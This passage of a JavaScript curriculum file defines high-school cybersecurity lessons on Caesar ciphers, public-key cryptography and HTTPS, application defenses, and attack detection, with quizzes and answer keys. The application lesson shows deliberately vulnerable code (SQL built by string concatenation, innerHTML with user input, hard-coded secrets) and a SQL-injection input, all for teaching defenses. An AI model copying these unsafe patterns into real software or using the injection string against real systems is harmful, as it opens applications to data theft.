    csta: ['3A-NI-06', '3A-NI-07', '3B-NI-04'], cte: ['A5.3', 'A5.2', '8.8'],
    wida: ['explain a process step by step with sequence words', 'compare two methods using comparative words', 'describe a pattern (letter shifts) in their own words'],
    warmup: { title: 'Secret message', scene: { paper: 'Decode this message. Each letter was moved 1 forward in the alphabet:\nJ MJLF DZCFS' },
      prompt: 'What does it say? How did you figure it out?', reveal: 'I LIKE CYBER. You shifted each letter back 1. That is a Caesar cipher with a key of 1, and it shows why tiny key spaces are easy to break.' },
    teach: [
      { kicker: 'Vocabulary', title: 'How encryption works', cards: [['Plaintext', 'Readable'], ['Cipher + key', 'Method + secret'], ['Ciphertext', 'Scrambled'], ['Decrypt', 'Key turns it back']], note: 'Encryption protects confidentiality.' },
      { kicker: 'Analyze risk', title: 'Caesar: easy to break', cards: [['Shift', 'Every letter moves the same amount'], ['Brute force', 'Only 25 keys to try'], ['Frequency analysis', 'E, T, A appear most']], note: 'Partner activity: encrypt a short message with a secret key and swap.' },
      { kicker: 'Mitigate risk', title: 'Modern symmetric encryption', cards: [['Symmetric', 'One shared key'], ['AES-128 / 256', 'Modern standard'], ['Data at rest', 'Disks, databases, backups'], ['Key problem', 'Sharing the key safely']], note: 'Encryption is two-way; hashing is one-way.' }
    ],
    guided: { title: 'Caesar practice (key 3)', items: [['Encrypt DOG', 'GRJ'], ['Encrypt SAFE', 'VDIH'], ['Decrypt FBEHU', 'CYBER'], ['How many keys does Caesar have?', '25']] },
    misconceptions: ['"Encryption and hashing are the same." Encryption can be reversed with the key; hashing cannot.', '"A secret method is enough." Modern security keeps the key secret; the method (AES) is public and well tested.', '"Longer keys are only a little stronger." Each extra bit doubles the number of keys.'],
    career: 'Cryptographers design and test ciphers. Security engineers choose encryption for databases, disks and backups and manage the keys.',
    exit: { scene: { paper: 'Ciphertext (Caesar, key 3): VHFUHW' }, qs: ['Decrypt it.', 'Why would AES be a better choice for real data?'], a: 'SECRET · AES has a huge key space (2^128 or 2^256 keys), so it cannot be brute forced like Caesar\'s 25 keys.' },
    classwork: {
      A: { title: 'Caesar cipher practice', skill: 'Analyze risk', instr: 'Use a key of 3 (A→D). Fill in the missing column.', cols: ['Plaintext', 'Ciphertext', 'Encrypt or decrypt?'],
        rows: [['DOG', 'GRJ', 'Encrypt'], ['SAFE', 'VDIH', 'Encrypt'], ['CYBER', 'FBEHU', 'Decrypt'], ['HELLO', 'KHOOR', 'Decrypt'], ['KEY', 'NHB', 'Encrypt']] },
      B: { title: 'Break the cipher', skill: 'Analyze risk · Detect attacks', scene: { paper: 'An intercepted message (Caesar cipher, key unknown):\n\nDWWDFN DW GDZQ\n\nHint: the most common letter in English is E, and short words like AT are common.' },
        qs: [['Find the key and decrypt the message. Show how you found it.', 3, 'Key 3: ATTACK AT DAWN. Try shifting back by different amounts (brute force) or match the 2-letter word DW to AT.'], ['Explain two reasons the Caesar cipher is weak.', 2, 'Only 25 possible keys (brute force), and letter patterns stay the same (frequency analysis).']] },
      C: { title: 'Choose the protection', skill: 'Mitigate risk', instr: 'Write whether to use encryption or hashing, and why.',
        items: [['Storing user passwords', 'Hashing (with a salt): the site only needs to check them, never read them.'], ['Protecting a backup of student records', 'Encryption (AES): IT must be able to restore and read it later.'], ['Checking a download was not changed', 'Hashing: compare the file\'s hash to the published hash.']] },
      D: [
        { q: 'Scrambled data after encryption is called…', a: ['Ciphertext', 'Plaintext', 'A hash table', 'A port'], c: 0 },
        { q: 'Symmetric encryption uses…', a: ['One shared key', 'A public and private key pair', 'No key', 'Only passwords'], c: 0 },
        { q: 'Which is the modern symmetric standard?', a: ['AES', 'Caesar', 'HTTP', 'FTP'], c: 0 },
        { q: 'Which can NOT be reversed to get the original data?', a: ['Hashing', 'AES encryption', 'Caesar cipher', 'Symmetric encryption'], c: 0 }
      ],
      reflect: ['If modern ciphers like AES are public, what keeps encrypted data safe?', 'The secret key. As long as the key is protected and long enough, attackers cannot decrypt the data.'],
      E: { pics: [['🔐 A secret that locks and unlocks data is a…', ['key', 'cable', 'printer'], 0], ['🔀 Scrambled text is…', ['ciphertext', 'plaintext', 'a menu'], 0]],
        bank: ['key', 'encrypt', 'decrypt', 'secret'], frames: [['I ___ my files so others cannot read them.', 'encrypt'], ['I use the key to ___ the message.', 'decrypt'], ['Keep the ___ safe.', 'key'], ['The key must stay ___.', 'secret']] }
    }
  }
});

CY.lesson({
  id: '5.4', title: 'Asymmetric Cryptography', tagline: 'Public and private keys, digital signatures, certificates and HTTPS',
  goal: 'Explain how public and private key pairs encrypt and sign, and how certificates and HTTPS use them to protect data in transit.',
  learn: [
    { h: 'A key pair', html: `<p><b>Asymmetric</b> (public key) cryptography uses two keys that work as a pair:</p>
      <ul><li>The <b>public key</b> can be shared with anyone.</li><li>The <b>private key</b> is kept secret by its owner, always.</li></ul>
      <p>What one key locks, only the other key in the pair can unlock.</p>`,
      tip: 'Think of a mailbox: anyone can drop a letter in the slot (public key), but only the owner has the key to open it (private key).' },
    { h: 'Two jobs: secrecy and signatures', html: `<ul><li><b>Encrypt for secrecy:</b> to send Maya a secret, encrypt with <b>Maya's public key</b>. Only <b>Maya's private key</b> can decrypt it.</li><li><b>Sign for proof:</b> Maya signs with <b>her private key</b>. Anyone can check the signature with <b>her public key</b>. A valid <b>digital signature</b> proves the message came from Maya (<b>authenticity</b>), was not changed (<b>integrity</b>), and she cannot deny sending it (<b>non-repudiation</b>).</li></ul>`,
      scene: { table: [['Goal', 'Sender uses', 'Receiver uses'], ['Keep it secret', "Receiver's PUBLIC key", "Receiver's PRIVATE key"], ['Prove who sent it', "Sender's PRIVATE key (sign)", "Sender's PUBLIC key (verify)"]] } },
    { h: 'Certificates and HTTPS', html: `<p>How do you know a public key really belongs to your bank? A <b>digital certificate</b> links a public key to a name (like bank.com), and is signed by a trusted <b>certificate authority (CA)</b>.</p>
      <p><b>HTTPS</b> (TLS) uses both kinds of cryptography: your browser checks the site's certificate, uses asymmetric cryptography to agree on a fresh <b>symmetric</b> session key, and then encrypts the rest of the visit with that fast symmetric key. This protects <b>data in transit</b>.</p>`,
      tip: 'A certificate warning in your browser can mean an on-path attacker or a fake site. Do not click through it.' }
  ],
  vocab: [['asymmetric encryption', 'encryption with a public and private key pair', 'cifrado asimétrico'], ['public key', 'the key you share with anyone', 'clave pública'],
    ['private key', 'the key only the owner keeps', 'clave privada'], ['digital signature', 'proof of who sent a message and that it was not changed', 'firma digital'],
    ['certificate', 'a file that links a public key to an identity', 'certificado'], ['certificate authority', 'a trusted group that signs certificates', 'autoridad de certificación'],
    ['data in transit', 'data moving across a network', 'datos en tránsito']],
  frames: ['To keep it secret, use the ___ key of the ___.', 'A digital signature proves ___.', 'HTTPS uses asymmetric keys to ___ and symmetric keys to ___.'],
  recap: 'Encrypt with the receiver\'s public key; only their private key decrypts. Sign with your private key; anyone verifies with your public key. Certificates prove whose key it is, and HTTPS uses both kinds of cryptography.',
  challenges: [
    { t: 'mc', q: 'Jordan wants to send Maya a secret message only she can read. Which key should Jordan encrypt with?', a: ['Maya\'s public key', 'Maya\'s private key', 'Jordan\'s public key', 'Jordan\'s private key'], c: 0,
      why: 'Anyone can use Maya\'s public key to lock a message, but only Maya\'s private key can unlock it.' },
    { t: 'mc', q: 'Maya wants to prove a message really came from her. Which key does she sign it with?', a: ['Her own private key', 'Her own public key', 'Jordan\'s public key', 'Jordan\'s private key'], c: 0,
      why: 'Only Maya has her private key, so a signature made with it proves she sent the message. Others verify it with her public key.' },
    { t: 'sort', q: 'Share it or keep it secret?', bins: ['Share with anyone', 'Never share'],
      items: [['Your public key', 0], ['Your private key', 1], ['A website\'s certificate', 0], ['The private key on the web server', 1]],
      why: 'Public keys and certificates are meant to be shared. Private keys must stay secret or the whole system fails.' },
    { t: 'sort', q: 'Which key is used for each step?', bins: ['Public key', 'Private key'],
      items: [['Encrypting a message TO someone', 0], ['Decrypting a message sent to you', 1], ['Signing a message you send', 1], ['Verifying someone else\'s signature', 0]],
      why: 'Secrecy: lock with their public key, unlock with their private key. Signatures: sign with your private key, verify with your public key.' },
    { t: 'mc', q: 'What does a valid digital signature prove? Choose the best answer.', a: ['Who sent the message and that it was not changed', 'That the message was sent quickly', 'That the message is short', 'That nobody else read it'], c: 0,
      why: 'Signatures give authenticity and integrity (and non-repudiation). They do not hide the message; encryption does that.' },
    { t: 'mc', q: 'What is the job of a certificate authority (CA)?', a: ['To vouch that a public key belongs to a certain website or person', 'To store everyone\'s private keys', 'To block websites', 'To create passwords'], c: 0,
      why: 'A CA signs certificates, so browsers can trust that bank.com\'s public key really belongs to bank.com.' },
    { t: 'order', q: 'Put the steps of starting an HTTPS connection in order.', items: ['Your browser connects to the website', 'The website sends its certificate', 'The browser checks the certificate is signed by a trusted CA', 'Browser and site use asymmetric cryptography to agree on a session key', 'The rest of the visit is encrypted with the symmetric session key'],
      why: 'Check identity first, then safely agree on a fast symmetric key, then use it for the whole visit.' },
    { t: 'mc', q: 'Why does HTTPS switch to a symmetric key after the start of the connection?', a: ['Symmetric encryption is much faster for lots of data', 'Asymmetric keys stop working after one minute', 'Symmetric keys need no secret', 'The website runs out of public keys'], c: 0,
      why: 'Asymmetric cryptography solves key sharing; symmetric encryption is fast for the actual data.' },
    { t: 'type', q: 'The key in a pair that you share with anyone is the ___ key. Type the missing word.', ans: ['public'], ph: 'one word',
      hint: 'The opposite of private.', why: 'Public keys are shared; private keys are never shared.' },
    { t: 'mc', q: 'Your browser shows "Your connection is not private. The certificate is not valid" on your bank\'s website at a coffee shop. What should you do?', a: ['Do not continue; it could be an on-path attack or a fake site', 'Click "continue anyway"', 'Type your password faster', 'Turn off the warning forever'], c: 0,
      why: 'Certificate errors can mean someone is intercepting the connection. Leave and try from a trusted network.' },
    { t: 'multi', q: 'Which are true about asymmetric cryptography? Choose all that apply.', a: ['It uses a public and private key pair', 'It helps two people share a secret key over the internet', 'It is used for digital signatures', 'Both people must already share the same secret key', 'The private key should be emailed to friends'],
      c: [0, 1, 2], why: 'Key pairs solve key sharing and enable signatures. No shared secret is needed in advance, and private keys are never shared.' },
    { t: 'mc', q: 'AP-style: A software company signs its updates. What does checking the signature protect against?', a: ['Installing an update that was changed or faked by an attacker', 'Slow downloads', 'Running out of storage', 'Weak Wi-Fi passwords'], c: 0,
      why: 'A valid signature from the company\'s private key proves the update is authentic and unchanged.' }
  ],
  teacher: {
    overview: 'Students learn how public and private key pairs work, which key to use to keep a message secret and which to use to sign it, how digital signatures give authenticity, integrity and non-repudiation, and how certificates, CAs and HTTPS combine asymmetric and symmetric cryptography to protect data in transit.',
    objectives: ['Explain public and private keys.', 'Choose the correct key for encrypting and for signing.', 'Explain what digital signatures prove.', 'Describe how certificates and CAs build trust.', 'Outline how HTTPS uses both asymmetric and symmetric cryptography.'],
    skills: [['Mitigate risk', 'choose keys and protocols to protect data in transit'], ['Analyze risk', 'judge certificate warnings'], ['Detect attacks', 'recognize signs of an on-path attack']],
    csta: ['3A-NI-06', '3A-NI-07', '3B-NI-04'], cte: ['A5.3', 'A5.2', '8.8'],
    wida: ['explain which key to use with if/then sentences', 'describe the HTTPS steps with sequence words', 'use an analogy (mailbox) to explain a concept to a partner'],
    warmup: { title: 'The mailbox', scene: { paper: 'Your house has a mailbox with a slot.\nAnyone can drop a letter in the slot.\nOnly you have the key to open the box.' },
      prompt: 'Who can send you mail? Who can read it?', reveal: 'Anyone can send (public key), only you can read (private key). That is how asymmetric encryption keeps messages secret.' },
    teach: [
      { kicker: 'How it works', title: 'The key pair', cards: [['Public key', 'Share with anyone'], ['Private key', 'Never share'], ['Rule', 'What one locks, only the other unlocks']], note: 'Mailbox analogy: slot = public key, owner\'s key = private key.' },
      { kicker: 'Two jobs', title: 'Secrecy vs. signatures', cards: [['Secret message', 'Lock with THEIR public key'], ['Read it', 'Unlock with YOUR private key'], ['Sign', 'With YOUR private key'], ['Verify', 'With THEIR public key']], note: 'This table is a favorite exam topic. Drill it with quick examples.' },
      { kicker: 'In real life', title: 'Certificates and HTTPS', cards: [['Certificate', 'Links a public key to a name'], ['CA', 'Trusted signer of certificates'], ['HTTPS', 'Asymmetric to agree on a key, symmetric for data'], ['Warning', 'Certificate errors = do not continue']], note: 'Show the lock icon and certificate details in a browser.' }
    ],
    guided: { title: 'Which key?', items: [['Send a secret to Ana', 'Ana\'s public key'], ['Read a secret sent to you', 'Your private key'], ['Sign your homework file', 'Your private key'], ['Check Ana\'s signature', 'Ana\'s public key']] },
    misconceptions: ['"You encrypt with your own private key to keep it secret." To keep it secret, use the receiver\'s public key.', '"A signature hides the message." Signatures prove who sent it and that it was not changed; encryption hides it.', '"The lock icon means the site is safe." It means the connection is encrypted; a phishing site can have a certificate too.'],
    career: 'PKI (public key infrastructure) engineers manage certificates for organizations. Security engineers configure HTTPS/TLS on websites and APIs.',
    exit: { scene: { paper: 'Leo wants to send Ana a secret file AND prove it came from him.' }, qs: ['Which key does he use to keep it secret?', 'Which key does he use to sign it?'], a: 'Ana\'s public key (only Ana\'s private key can decrypt) · Leo\'s own private key (Ana verifies with Leo\'s public key).' },
    classwork: {
      A: { title: 'Which key?', skill: 'Mitigate risk', instr: 'Write which key is used (whose, and public or private).', cols: ['Task', 'Key used', 'Why'],
        rows: [['Ana sends Leo a secret', "Leo's public key", 'Only Leo\'s private key can decrypt'], ['Leo reads Ana\'s secret', "Leo's private key", 'It pairs with his public key'], ['Ana signs a message', "Ana's private key", 'Only Ana has it, so it proves she signed'], ['Leo checks Ana\'s signature', "Ana's public key", 'Anyone can verify with the public key'], ['A website proves its identity', "The site's certificate (public key, signed by a CA)", 'The CA vouches for the key']] },
      B: { title: 'Follow the HTTPS connection', skill: 'Analyze risk · Detect attacks', scene: { paper: 'Maya connects to her bank at a coffee shop.\n1. The browser receives a certificate for "bank-secure-login.co".\n2. It is signed by "Free Cert Service", which the browser does not trust.\n3. The browser shows: "Your connection is not private."\n4. Maya thinks: "I\'ll just click Continue."' },
        qs: [['What two clues show something is wrong?', 2, 'The certificate name does not match the real bank domain, and it is not signed by a trusted CA (browser warning).'], ['What attack might be happening, and what should Maya do?', 3, 'An on-path attack or a fake site. She should not continue, close the page, and use a trusted network or the bank\'s app later.']] },
      C: { title: 'Symmetric or asymmetric?', skill: 'Mitigate risk', instr: 'Write which kind of cryptography fits best, and why.',
        items: [['Encrypting a whole 500 GB disk', 'Symmetric (AES): fast for large data.'], ['Sharing a secret key with a website you have never visited', 'Asymmetric: use the site\'s public key to agree on a key safely.'], ['Proving a software update came from the company', 'Asymmetric digital signature with the company\'s private key.']] },
      D: [
        { q: 'To send Ana a secret, encrypt with…', a: ['Ana\'s public key', 'Ana\'s private key', 'Your public key', 'No key'], c: 0 },
        { q: 'A digital signature is made with the sender\'s…', a: ['Private key', 'Public key', 'Password hash', 'Certificate authority'], c: 0 },
        { q: 'Who signs website certificates?', a: ['A certificate authority', 'The user', 'The Wi-Fi router', 'The browser'], c: 0 },
        { q: 'After the start, HTTPS encrypts the data with…', a: ['A symmetric session key', 'The private key only', 'A Caesar cipher', 'Nothing'], c: 0 }
      ],
      reflect: ['Why must a private key never be shared?', 'Anyone with it could read secrets sent to the owner and sign messages pretending to be them.'],
      E: { pics: [['📬 Anyone can use my ___ key.', ['public', 'private', 'house'], 0], ['🔑 Only I keep my ___ key.', ['private', 'public', 'car'], 0]],
        bank: ['public', 'private', 'sign', 'certificate'], frames: [['I share my ___ key.', 'public'], ['I never share my ___ key.', 'private'], ['I ___ the file to prove it is from me.', 'sign'], ['The website shows a ___.', 'certificate']] }
    }
  }
});

CY.lesson({
  id: '5.5', title: 'Protecting Applications', tagline: 'Input validation, parameterized queries, output encoding, patching and secure design',
  goal: 'Choose the right defense for each application attack, and explain how secure design, testing and patching keep apps safe.',
  learn: [
    { h: 'Defend against injection', html: `<ul><li><b>Input validation:</b> check that input matches what is expected (a zip code is 5 digits, an age is a number from 5 to 120). Prefer an <b>allow list</b> of what is OK over trying to block every bad thing.</li><li><b>Parameterized queries</b> (prepared statements): the app sends the SQL command and the user's input <b>separately</b>, so the database treats input only as data, never as code. This is the main fix for <b>SQL injection</b>.</li><li><b>Output encoding:</b> before showing user input on a page, turn special characters like <code>&lt;</code> into harmless text (<code>&amp;lt;</code>), so a script is displayed instead of run. This is the main fix for <b>XSS</b>.</li></ul>`,
      scene: { log: ['UNSAFE:  query = "SELECT * FROM users WHERE name = \'" + input + "\'"', 'SAFE:    query = "SELECT * FROM users WHERE name = ?"   run(query, [input])'] },
      tip: 'Validation checks input on the way in. Encoding makes output safe on the way out. Parameterized queries keep data and code apart.' },
    { h: 'Fix access control and errors', html: `<ul><li>Check <b>authorization on the server for every request</b> (does this user own record 1043?), not just by hiding buttons.</li><li>Show <b>generic error messages</b> to users ("Something went wrong") and keep details in logs. Detailed errors can reveal database names and code.</li><li>Lock accounts or slow down after repeated failed logins (<b>rate limiting</b>).</li></ul>` },
    { h: 'Build security in', html: `<ul><li><b>Secure by design:</b> plan security from the start, not at the end.</li><li><b>Patch management:</b> keep the app's libraries and frameworks updated.</li><li><b>Secrets management:</b> never put passwords or API keys in code or public repositories.</li><li><b>Testing:</b> code reviews, automated security scanners, and penetration tests.</li><li><b>Backups</b> of app data so it can be restored after an attack.</li></ul>` }
  ],
  vocab: [['input validation', 'checking that input is what the app expects', 'validación de entradas'], ['allow list', 'a list of what is allowed; everything else is blocked', 'lista de permitidos'],
    ['parameterized query', 'a database command that keeps user input separate as data', 'consulta parametrizada'], ['output encoding', 'turning special characters into safe text before showing them', 'codificación de salida'],
    ['secure by design', 'planning security from the start', 'seguro desde el diseño'], ['library', 'code written by others that an app uses', 'biblioteca (de código)'],
    ['penetration test', 'an approved attack to find weaknesses', 'prueba de penetración']],
  frames: ['The best defense against ___ is ___.', 'This input should be rejected because ___.', 'The app should check ___ on the server.'],
  recap: 'Validate input (allow lists), use parameterized queries for SQL, encode output for XSS, check authorization on every request, keep libraries patched, hide secrets, test, and back up.',
  challenges: [
    { t: 'sort', q: 'Match each attack to its best defense.', bins: ['Parameterized queries', 'Output encoding', 'Server-side authorization check'],
      items: [['SQL injection in the login form', 0], ['A script hidden in a forum comment', 1], ['Changing id=1042 to id=1043 to see another student\'s grades', 2]],
      why: 'Parameterized queries stop SQL injection, output encoding stops XSS, and checking ownership on the server stops broken access control.' },
    { t: 'mc', q: 'Which is the main fix for SQL injection?', a: ['Parameterized queries (prepared statements)', 'A longer Wi-Fi password', 'A faster database server', 'Hiding the login page'], c: 0,
      why: 'Parameterized queries send input separately, so it can never become part of the SQL command.' },
    { t: 'spot', title: 'Code review', mono: true, q: 'Tap each line of code that is unsafe.',
      lines: ['query = "SELECT * FROM grades WHERE id = " + userInput', 'db.run("SELECT * FROM grades WHERE id = ?", [userInput])', 'page.innerHTML = comment', 'page.textContent = comment', 'const API_KEY = "sk_live_9f8a7b6c5d"', 'if (!user.ownsRecord(id)) return deny()'],
      c: [0, 2, 4], hint: 'Look for input glued into SQL, input put into the page as HTML, and secrets written in the code.',
      why: 'Gluing input into SQL allows injection, innerHTML can run a script (XSS), and a key written in code can leak. The parameterized query, textContent and ownership check are the safe versions.' },
    { t: 'sort', q: 'Should a zip code field accept this input? (Allow list: exactly 5 digits.)', bins: ['Accept', 'Reject'],
      items: [['92618', 0], ['9261', 1], ['92618\' OR 1=1 --', 1], ['10001', 0], ['ABCDE', 1], ['9 2 6 1 8', 1]],
      why: 'An allow list accepts only exactly 5 digits. Everything else, including attacks, is rejected.' },
    { t: 'mc', q: 'Why is an allow list usually better than a block list for input validation?', a: ['It is easier to list what is OK than every possible attack', 'It makes the app run faster', 'It removes the need for HTTPS', 'Block lists are illegal'], c: 0,
      why: 'Attackers keep inventing new bad inputs, but the set of good inputs (like 5 digits) stays small.' },
    { t: 'mc', q: 'A login page shows: "Error: table USERS column PW_HASH not found in database prod_school." What is the problem?', a: ['The error reveals internal details that help attackers', 'The error is too short', 'The page needs more colors', 'Nothing, detailed errors are good for users'], c: 0,
      why: 'Show users a generic message and keep details in logs. Detailed errors leak database names and structure.' },
    { t: 'type', q: 'Turning characters like the less-than sign into harmless text before showing them on a page, to stop XSS, is called output ___. Type the missing word.', ans: ['encoding', 'escaping'], ph: 'one word',
      hint: 'It "encodes" the output.', why: 'Output encoding makes a script show as plain text instead of running.' },
    { t: 'multi', q: 'Which are parts of building apps securely? Choose all that apply.', a: ['Keeping libraries and frameworks updated', 'Code reviews and security scans', 'Planning security from the start', 'Putting API keys in a public code repository', 'Showing full error details to every visitor'],
      c: [0, 1, 2], why: 'Patching, testing and secure design are good practice. Public secrets and detailed errors help attackers.' },
    { t: 'mc', q: 'A developer uploads code to a public website, and it includes the database password. What should happen?', a: ['Change (rotate) the password right away and remove secrets from code', 'Nothing, nobody reads code', 'Make the password longer next year', 'Delete the website'], c: 0,
      why: 'Once a secret is public, assume it is stolen. Rotate it and keep secrets in a secure vault or environment settings.' },
    { t: 'order', q: 'Put these app-building steps in a secure order.', items: ['Plan the security requirements', 'Write the code', 'Review the code and run security scans', 'Fix the problems found', 'Release the app and keep patching it'],
      why: 'Secure by design: plan security first, test before release, and keep updating after.' },
    { t: 'mc', q: 'A company hires a team to attack its app, with permission, to find weaknesses before criminals do. What is this?', a: ['A penetration test', 'A DDoS attack', 'Phishing', 'A data breach'], c: 0,
      why: 'Penetration testers are authorized ethical hackers. Permission is what makes it legal.' },
    { t: 'mc', q: 'AP-style: A website shows each user\'s comment on a public page. Which control best prevents cross-site scripting?', a: ['Encode the comments as plain text before showing them', 'Encrypt the database', 'Use a longer admin password', 'Add a CAPTCHA to the home page'], c: 0,
      why: 'Output encoding turns any script in a comment into harmless text for every viewer.' }
  ],
  teacher: {
    overview: 'Students match application attacks to defenses: input validation with allow lists, parameterized queries for SQL injection, output encoding for XSS, server-side authorization checks, generic errors and rate limiting. They review code for unsafe lines and learn secure design practices: patching libraries, managing secrets, code review, scanning and penetration testing.',
    objectives: ['Match each app attack to its best defense.', 'Apply allow-list input validation.', 'Spot unsafe code (string-built SQL, innerHTML, hard-coded secrets).', 'Explain secure by design, patch management and penetration testing.'],
    skills: [['Mitigate risk', 'choose app defenses'], ['Analyze risk', 'review code and settings for weaknesses'], ['Detect attacks', 'know which inputs a defense would stop']],
    csta: ['3B-NI-04', '3A-NI-06', '3A-NI-07'], cte: ['A5.3', 'A5.2', '8.8'],
    wida: ['match problems to solutions and explain with because', 'give recommendations with should', 'describe the steps of building an app with sequence words'],
    warmup: { title: 'The bouncer\'s list', scene: { paper: 'Club A: the bouncer has a list of 500 people who are NOT allowed in.\nClub B: the bouncer has a list of the 40 people who ARE allowed in.' },
      prompt: 'Which club is easier to sneak into? Why?', reveal: 'Club A: anyone not on the bad list gets in. Club B uses an allow list, the safer way to check input in apps too.' },
    teach: [
      { kicker: 'Mitigate risk', title: 'Match the defense', cards: [['SQL injection', 'Parameterized queries'], ['XSS', 'Output encoding'], ['Broken access control', 'Check ownership on the server'], ['Any input', 'Validate with an allow list']], note: 'Show the unsafe vs. safe query from the Learn page.' },
      { kicker: 'Analyze risk', title: 'Code review clues', cards: [['"..." + input', 'Input glued into SQL'], ['innerHTML = input', 'Can run scripts'], ['API_KEY = "..."', 'Secret in code'], ['Detailed errors', 'Leak internal info']], note: 'No coding experience needed: students look for patterns.' },
      { kicker: 'Secure by design', title: 'Build it in', cards: [['Plan', 'Security requirements first'], ['Patch', 'Update libraries'], ['Test', 'Reviews, scanners, pen tests'], ['Recover', 'Backups of app data']], note: 'Pen testing is legal only with written permission.' }
    ],
    guided: { title: 'Best defense?', items: [['SQL injection on a search box', 'Parameterized queries'], ['Script in a profile bio', 'Output encoding'], ['Age field accepts "abc"', 'Input validation (numbers 5 to 120)'], ['Database password in public code', 'Rotate it; use a secrets vault']] },
    misconceptions: ['"Hiding the admin button secures the admin page." The server must check authorization on every request.', '"Block lists catch every attack." Attackers find new inputs; allow lists are safer.', '"Security testing happens at the end." Secure by design builds it in from the start.'],
    career: 'Application security engineers review code and set up scanners. Developers with secure coding skills are in high demand. Penetration testers attack apps with permission.',
    exit: { scene: { log: ['query = "SELECT * FROM books WHERE title = \'" + search + "\'"', 'resultsDiv.innerHTML = "You searched for: " + search'] }, qs: ['Name the attack each line allows.', 'Give the fix for each.'], a: 'Line 1: SQL injection, fix with a parameterized query · line 2: XSS, fix with output encoding (textContent).' },
    classwork: {
      A: { title: 'Attack and defense', skill: 'Mitigate risk', instr: 'Write the best defense for each attack and how it works.', cols: ['Attack', 'Best defense', 'How it works'],
        rows: [['SQL injection', 'Parameterized queries', 'Input is sent separately and treated only as data'], ['Cross-site scripting', 'Output encoding', 'Special characters show as text instead of running'], ['Broken access control', 'Server-side authorization check', 'The server checks the user owns the record'], ['Password guessing on login', 'Rate limiting / lockout + MFA', 'Slows or stops repeated tries'], ['Old library with a known hole', 'Patch management', 'Update to the fixed version']] },
      B: { title: 'Code review', skill: 'Analyze risk · Mitigate risk', scene: { log: ['1  const DB_PASSWORD = "Spring2026!";', '2  let q = "SELECT * FROM students WHERE name = \'" + req.name + "\'";', '3  db.run(q);', '4  page.innerHTML = "Welcome, " + req.name;', '5  if (error) show(error.fullDetails);', '6  // no check that the user owns the record they asked for'] },
        qs: [['Find four security problems in this code. Give the line number for each.', 4, 'Line 1: secret in code; lines 2-3: SQL injection (input glued into SQL); line 4: XSS (innerHTML); line 5: detailed errors shown to users; line 6: broken access control.'], ['Rewrite or describe the fix for each problem.', 4, 'Move the password to a secrets vault/env; use a parameterized query; use textContent / output encoding; show a generic error and log details; check ownership on the server.']] },
      C: { title: 'Allow list practice', skill: 'Mitigate risk', instr: 'Write an allow-list rule for each input field.',
        items: [['Student ID', 'Exactly 6 digits (0-9), nothing else.'], ['Grade level', 'One of the values 6, 7, 8, 9, 10, 11, 12.'], ['Email address', 'Letters, numbers, . _ - before one @ and a valid domain; under 100 characters.']] },
      D: [
        { q: 'The main defense against SQL injection is…', a: ['Parameterized queries', 'Output encoding', 'A bigger server', 'Hiding the form'], c: 0 },
        { q: 'The main defense against XSS is…', a: ['Output encoding', 'Parameterized queries', 'A guest network', 'Antivirus'], c: 0 },
        { q: 'An allow list…', a: ['Accepts only known-good input', 'Blocks only known-bad input', 'Allows everything', 'Encrypts input'], c: 0 },
        { q: 'A penetration test is legal when…', a: ['The owner gave permission', 'You are curious', 'It is a weekend', 'You use a VPN'], c: 0 }
      ],
      reflect: ['Why is it cheaper to build security in at the start than to add it at the end?', 'Fixing a design after release means rewriting code, patching users and maybe cleaning up a breach. Planning first avoids that.'],
      E: { pics: [['✅ A list of what is allowed is an…', ['allow list', 'enemy list', 'menu'], 0], ['🔄 Updating code to fix holes is…', ['patching', 'phishing', 'painting'], 0]],
        bank: ['check', 'update', 'test', 'secret'], frames: [['Apps should ___ every input.', 'check'], ['We ___ the app before we release it.', 'test'], ['Keep the password ___.', 'secret'], ['We ___ old libraries.', 'update']] }
    }
  }
});

CY.lesson({
  id: '5.6', title: 'Detecting Attacks on Data and Applications', tagline: 'App logs, audit logs, file integrity, hashes and baselines',
  goal: 'Use application logs, database audit logs and file hashes to detect attacks on data and apps, and compare activity to a normal baseline.',
  learn: [
    { h: 'Where the evidence is', html: `<ul><li><b>Application / web logs:</b> every request, login and error (look for injection patterns and many errors).</li><li><b>Database audit logs:</b> who read or changed which records, and when.</li><li><b>File integrity monitoring (FIM):</b> alerts when important files change unexpectedly.</li><li><b>Data loss prevention (DLP):</b> watches for sensitive data (like SSNs) leaving the organization.</li></ul>` },
    { h: 'Baselines: know normal', html: `<p>A <b>baseline</b> is a picture of normal activity. Anything far from it is worth a look:</p>
      <ul><li>A teacher account normally views 30 records a day; today it exported 4,000.</li><li>Logins usually come from the school; tonight one came from another country at 3 a.m.</li><li>The app usually has 5 errors an hour; now it has 900, all from one address.</li></ul>`,
      scene: { table: [['Account', 'Normal records viewed / day', 'Today'], ['t.wilson (teacher)', '25 to 40', '31'], ['c.ramos (counselor)', '40 to 70', '4,812 (exported at 02:14)'], ['a.kim (office)', '60 to 100', '84']] },
      tip: 'c.ramos is far outside the baseline, at a strange time. That could be a stolen account exfiltrating data.' },
    { h: 'Hashes prove integrity', html: `<p>A <b>hash</b> of a file is like a fingerprint. If even one character changes, the hash is completely different. Defenders:</p>
      <ul><li>Compare a download's hash to the hash the maker published.</li><li>Store hashes of important files and re-check them (that is what FIM does).</li><li>Use hashes in investigations to prove evidence was not changed.</li></ul>`,
      scene: { log: ['grades_export.csv   SHA-256: 3f9a...c21e   (Monday)', 'grades_export.csv   SHA-256: 3f9a...c21e   (Tuesday)  same → unchanged', 'login.php           SHA-256: 8b02...77d0   (Monday)', 'login.php           SHA-256: e41c...09ab   (Tuesday)  DIFFERENT → changed!'] } }
  ],
  vocab: [['audit log', 'a record of who read or changed data', 'registro de auditoría'], ['baseline', 'what normal activity looks like', 'línea base'],
    ['file integrity monitoring', 'alerts when important files change', 'monitoreo de integridad de archivos'], ['hash', 'a fingerprint of data that changes if the data changes', 'hash (función resumen)'],
    ['data loss prevention', 'tools that stop sensitive data from leaving', 'prevención de pérdida de datos'], ['exfiltration', 'secretly sending stolen data out', 'exfiltración'],
    ['anomaly', 'something different from normal', 'anomalía']],
  frames: ['This activity is outside the baseline because ___.', 'The hash changed, so ___.', 'The audit log shows ___ at ___.'],
  recap: 'Read app logs for injection and error floods, audit logs for unusual data access, and file hashes for changes. Compare everything to a baseline of normal.',
  challenges: [
    { t: 'spot', title: 'Web application log', mono: true, q: 'Tap each request that shows an attack on the app.',
